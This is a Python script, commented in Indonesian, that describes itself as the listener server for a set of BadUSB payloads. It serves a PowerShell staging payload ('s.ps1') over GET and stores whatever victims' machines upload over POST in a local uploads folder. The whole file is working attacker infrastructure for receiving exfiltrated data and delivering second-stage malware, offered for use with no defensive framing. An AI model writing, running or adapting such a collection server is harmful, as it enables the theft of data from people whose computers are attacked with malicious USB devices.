#!/usr/bin/env python3
"""
Listener server untuk semua payload badusb.
  python server_upload.py            -> listen 0.0.0.0:8080
  python server_upload.py 9000       -> port custom
Terima POST (file upload) + GET (serve s.ps1 payload staging).
File masuk disimpan dalam ./uploads/
"""
import os, sys, datetime
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 8080
HERE = os.path.dirname(os.path.abspath(__file__))
OUT = os.path.join(HERE, "uploads")
os.makedirs(OUT, exist_ok=True)

class H(BaseHTTPRequestHandler):
    def _ok(self, body=b"OK", ctype="text/plain"):
        self.send_response(200)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_GET(self):
        name = self.path.strip("/").split("?")[0]
        f = os.path.join(HERE, name)
        if name and os.path.isfile(f):
            data = open(f, "rb").read()
            print(f"[GET ] served {name} ({len(data)} bytes)")
            self._ok(data, "text/plain")
        else:
            print(f"[GET ] {self.path} -> 200 empty")
            self._ok(b"OK")

    def do_POST(self):
        n = int(self.headers.get("Content-Length") or 0)
        data = self.rfile.read(n) if n else b""
        ts = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
        fn = os.path.basename(self.path.strip("/").split("?")[0]) or "upload"
        path = os.path.join(OUT, f"{ts}_{fn}.bin")
        with open(path, "wb") as fh:
            fh.write(data)
        print(f"[POST] {self.path} <- {len(data)} bytes -> {path}")
        self._ok(b"OK")

    def log_message(self, *a):
        pass

print(f"[*] Listening on 0.0.0.0:{PORT}  ->  {OUT}")
ThreadingHTTPServer(("0.0.0.0", PORT), H).serve_forever()
